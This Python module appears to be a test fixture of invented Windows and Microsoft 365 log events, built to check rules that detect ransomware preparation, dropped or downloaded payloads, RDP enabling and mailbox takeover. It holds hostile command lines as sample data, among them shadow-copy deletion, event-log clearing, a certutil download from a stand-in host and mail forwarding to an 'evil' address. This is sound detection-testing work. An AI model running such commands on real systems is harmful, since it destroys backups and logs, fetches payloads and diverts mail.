"""Invented events for the shipped sequence rules (rules/windows/sequences.yaml, rules/m365/sequences.yaml).

SAMPLES gives, for each rule, rows it must find as one sequence and near misses it must not: the
same steps on another host, in another order, too far apart, or joined to another session, file or
account. Each set of rows is on hosts or accounts of its own, so that they can share a store.
tests/backend/test_sequence_rules.py runs the rules on them, and tools/parity_fixture.py holds the
browser engine to the same findings. Hosts, accounts and addresses are made up."""

from __future__ import annotations

import json
from collections.abc import Callable
from typing import Any

import rule_samples
from rule_samples import SEC, SYSMON, T_WORK, ev

from services.parsers import m365

Rows = list[dict[str, Any]]
MINUTE = 60_000
CMD = r"C:\Windows\System32\cmd.exe"
OUTSIDE = "203.0.113.50"


def _run(host: str, minute: float, cmd: str, image: str = CMD, guid: str = "{1}", parent: str = "{0}") -> dict[str, Any]:
    data = {"Image": image, "CommandLine": cmd, "ProcessGuid": guid, "ParentProcessGuid": parent, "ParentImage": CMD, "User": "CORP\\alice"}
    return ev(1, SYSMON, data, T_WORK + int(minute * MINUTE), computer=host)


def _file(host: str, minute: float, path: str, image: str = CMD) -> dict[str, Any]:
    return ev(11, SYSMON, {"Image": image, "TargetFilename": path, "ProcessGuid": "{0}"}, T_WORK + int(minute * MINUTE), computer=host)


def _connect(host: str, minute: float, guid: str, ip: str, port: int = 443, initiated: str = "true", image: str = CMD) -> dict[str, Any]:
    data = {"Image": image, "ProcessGuid": guid, "DestinationIp": ip, "DestinationPort": port, "Initiated": initiated, "SourceIp": "10.0.0.7"}
    return ev(3, SYSMON, data, T_WORK + int(minute * MINUTE), computer=host)


def _sec(host: str, minute: float, event_id: int, **data: Any) -> dict[str, Any]:
    return ev(event_id, SEC, data, T_WORK + int(minute * MINUTE), computer=host)


def _logon(host: str, minute: float, session: str, kind: int = 3, ip: str = "10.0.0.66") -> dict[str, Any]:
    return _sec(host, minute, 4624, TargetUserName="admin", TargetDomainName="CORP", TargetLogonId=session, LogonType=kind, IpAddress=ip)


def _notes(host: str, minute: float, folder: str, name: str = "HOW_TO_RESTORE_FILES.txt") -> Rows:
    return [_file(host, minute + i / 60, rf"{folder}\{i}\{name}") for i in range(10)]


def _ransomware(h: str) -> tuple[Rows, list[Rows]]:
    shadows = "vssadmin.exe delete shadows /all /quiet"
    stops = lambda host, at: [_run(host, at + i / 60, f"net stop svc{i} /y") for i in range(5)]  # noqa: E731
    return (
        [*stops(f"{h}A", 0), _run(f"{h}A", 5, shadows), *_notes(f"{h}A", 9, r"C:\Users\alice\Documents")],
        [
            [_run(f"{h}B", 0, shadows), _run(f"{h}B", 1, "wmic shadowcopy delete")],  # one kind of preparation, twice
            [_run(f"{h}C", 0, shadows), _run(f"{h}C", 45, "wevtutil cl Security")],  # too far apart
            [_run(f"{h}D", 0, shadows), _run(f"{h}E", 1, "wevtutil cl Security")],  # on two hosts
            [*stops(f"{h}F", 0), *_notes(f"{h}F", 2, r"C:\Program Files\Python310\Lib", "README.txt")],  # an installer
            [_run(f"{h}G", 0, "net stop Spooler"), _run(f"{h}G", 1, "wevtutil cl Application")],  # one service only
        ],
    )


def _session_deploys(h: str) -> tuple[Rows, list[Rows]]:
    service = lambda host, at, session: _sec(
        host, at, 4697, SubjectUserName="admin", SubjectLogonId=session, ServiceName="abcd", ServiceFileName="%SystemRoot%\\abcd.exe"
    )  # noqa: E731,E501
    return (
        [_logon(f"{h}A", 0, "0x1a2b"), service(f"{h}A", 1, "0x1a2b")],
        [
            [_logon(f"{h}B", 0, "0x1a2b"), service(f"{h}B", 1, "0x3e7")],  # installed by another session
            [service(f"{h}C", 0, "0x1a2b"), _logon(f"{h}C", 1, "0x1a2b")],  # the other way round
            [_logon(f"{h}D", 0, "0x1a2b", kind=2), service(f"{h}D", 1, "0x1a2b")],  # logged on at the console
        ],
    )


def _share_service(h: str) -> tuple[Rows, list[Rows]]:
    write = lambda host, name, mask: _sec(  # noqa: E731
        host, 0, 5145, SubjectUserName="admin", IpAddress="10.0.0.66", ShareName="\\\\*\\ADMIN$", RelativeTargetName=name, AccessMask=mask
    )
    service = lambda host, at: _sec(host, at, 4697, SubjectUserName="admin", SubjectLogonId="0x9", ServiceName="abcd", ServiceFileName="%SystemRoot%\\abcd.exe")  # noqa: E731,E501
    return (
        [write(f"{h}A", "abcd.exe", "0x120196"), service(f"{h}A", 1)],
        [
            [write(f"{h}B", "abcd.exe", "0x120089"), service(f"{h}B", 1)],  # read, not written
            [write(f"{h}C", "notes.txt", "0x120196"), service(f"{h}C", 1)],  # not a program
            [write(f"{h}D", "abcd.exe", "0x120196"), service(f"{h}D", 6)],  # too late
        ],
    )


def _task(h: str) -> tuple[Rows, list[Rows]]:
    task = lambda host, at, event_id, name, user="admin": _sec(host, at, event_id, SubjectUserName=user, SubjectLogonId="0x9", TaskName=name)  # noqa: E731
    return (
        [task(f"{h}A", 0, 4698, "\\qwerty"), task(f"{h}A", 1, 4699, "\\qwerty")],
        [
            [task(f"{h}B", 0, 4698, "\\one"), task(f"{h}B", 1, 4699, "\\two")],  # another task
            [task(f"{h}C", 0, 4699, "\\qwerty"), task(f"{h}C", 1, 4698, "\\qwerty")],  # replaced, not removed
            [task(f"{h}D", 0, 4698, "\\qwerty", f"{h}D$"), task(f"{h}D", 1, 4699, "\\qwerty")],  # by the system
        ],
    )


def _dropped(h: str) -> tuple[Rows, list[Rows]]:
    path, script = r"C:\Users\alice\AppData\Local\Temp\u.exe", r"C:\Windows\System32\wscript.exe"
    return (
        [_file(f"{h}A", 0, path, script), _run(f"{h}A", 1, path, path, "{7}"), _connect(f"{h}A", 2, "{7}", OUTSIDE, image=path)],
        [
            [_file(f"{h}B", 0, path, script), _run(f"{h}B", 1, path, path, "{7}"), _connect(f"{h}B", 2, "{7}", "10.0.0.9", image=path)],  # inside
            [_file(f"{h}C", 0, path, script), _run(f"{h}C", 1, path, path, "{7}"), _connect(f"{h}C", 2, "{8}", OUTSIDE)],  # another process
            [_file(f"{h}D", 0, path, script), _run(f"{h}D", 1, "v.exe", r"C:\Tools\v.exe", "{7}"), _connect(f"{h}D", 2, "{7}", OUTSIDE)],  # another file
        ],
    )


def _download(h: str) -> tuple[Rows, list[Rows]]:
    get, path = "certutil -urlcache -f http://dl.example.test/u.exe u.exe", r"C:\Users\Public\u.exe"
    return (
        [_run(f"{h}A", 0, get, guid="{5}", parent="{4}"), _run(f"{h}A", 1, path, path, "{6}", "{4}")],
        [
            [_run(f"{h}B", 0, get, guid="{5}", parent="{4}"), _run(f"{h}B", 1, path, path, "{6}", "{3}")],  # another parent
            [_run(f"{h}C", 0, get, guid="{5}", parent="{4}"), _run(f"{h}C", 1, "u", r"C:\Windows\u.exe", "{6}", "{4}")],  # a program of Windows
        ],
    )


def _rdp(h: str) -> tuple[Rows, list[Rows]]:
    switch = lambda host, at, value: _run(  # noqa: E731
        host, at, rf'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d {value} /f'
    )
    return (
        [switch(f"{h}A", 0, 0), _logon(f"{h}A", 30, "0x77", kind=10)],
        [
            [switch(f"{h}B", 0, 1), _logon(f"{h}B", 30, "0x77", kind=10)],  # switched off
            [_logon(f"{h}C", 0, "0x77", kind=10), switch(f"{h}C", 30, 0)],  # already in use
        ],
    )


def _audit(user: str, minute: float, operation: str, **parameters: str) -> dict[str, Any]:
    at = m365.datetime.fromtimestamp((T_WORK + int(minute * MINUTE)) / 1000, tz=m365.UTC).strftime("%Y-%m-%dT%H:%M:%S")
    entra = operation.endswith(".") or operation.startswith("UserLog")
    record = {
        "Id": f"{user}-{minute}-{operation}",
        "CreationTime": at,
        "Operation": operation,
        "Workload": "AzureActiveDirectory" if entra else "Exchange",
        "UserId": user,
        "ClientIP": OUTSIDE,
        "ObjectId": user,
    }
    if parameters:
        record["Parameters"] = [{"Name": k, "Value": v} for k, v in parameters.items()]
    return m365.ual_row(record)


def _takeover(u: str) -> tuple[Rows, list[Rows]]:
    a = lambda n: f"{u}{n}@corp.example.test"  # noqa: E731
    return (
        [_audit(a(1), 0, "New-InboxRule", Name=".", DeleteMessage="True"), _audit(a(1), 60, "Set-Mailbox", ForwardingSmtpAddress="smtp:x@evil.example.test")],
        [
            [_audit(a(2), 0, "New-InboxRule", Name=".", DeleteMessage="True"), _audit(a(2), 9, "Set-InboxRule", Name=".", MarkAsRead="True")],  # one kind
            [_audit(a(3), 0, "New-InboxRule", Name=".", DeleteMessage="True"), _audit(a(4), 9, "Consent to application.")],  # two accounts
            [_audit(a(5), 0, "New-InboxRule", Name="n", MoveToFolder="Projects"), _audit(a(5), 9, "User registered security info.")],  # an ordinary rule
            [_audit(a(6), 0, "User registered security info."), _audit(a(6), 25 * 60, "Consent to application.")],  # a day later
        ],
    )


def _guessed(u: str) -> tuple[Rows, list[Rows]]:
    a = lambda n: f"{u}{n}@corp.example.test"  # noqa: E731
    fails = lambda n, k=5: [_audit(a(n), i, "UserLoginFailed") for i in range(k)]  # noqa: E731
    return (
        [*fails(1), _audit(a(1), 10, "UserLoggedIn"), _audit(a(1), 30, "User registered security info.")],
        [
            [*fails(2, 4), _audit(a(2), 10, "UserLoggedIn"), _audit(a(2), 30, "User registered security info.")],  # four failures
            [*fails(3), _audit(a(3), 30, "User registered security info.")],  # never signed in
            [_audit(a(4), -9, "UserLoggedIn"), *fails(4), _audit(a(4), 30, "User registered security info.")],  # signed in before
        ],
    )


SCENARIOS: dict[str, tuple[str, Callable[[str], tuple[Rows, list[Rows]]]]] = {
    "win-seq-ransomware-preparation": ("RW", _ransomware),
    "win-seq-network-session-deploys": ("NS", _session_deploys),
    "win-seq-share-write-then-service": ("SH", _share_service),
    "win-seq-task-created-then-deleted": ("TA", _task),
    "win-seq-dropped-by-script-run-connects": ("DR", _dropped),
    "win-seq-download-tool-then-run": ("DL", _download),
    "win-seq-rdp-opened-then-used": ("RD", _rdp),
    "m365-seq-mailbox-takeover": ("takeover", _takeover),
    "m365-seq-guessed-password-then-persistence": ("guessed", _guessed),
}
_record = rule_samples._rec[0]
SAMPLES: dict[str, tuple[Rows, list[Rows]]] = {rule: build(prefix) for rule, (prefix, build) in SCENARIOS.items()}
rule_samples._rec[0] = _record  # the record numbers of rule_samples stay as they are without this module


def rows() -> Rows:
    """Every sample in one list, for one store: each rule finds its own once and none of the near misses."""
    return [json.loads(json.dumps(r, default=str)) for match, misses in SAMPLES.values() for part in (match, *misses) for r in part]
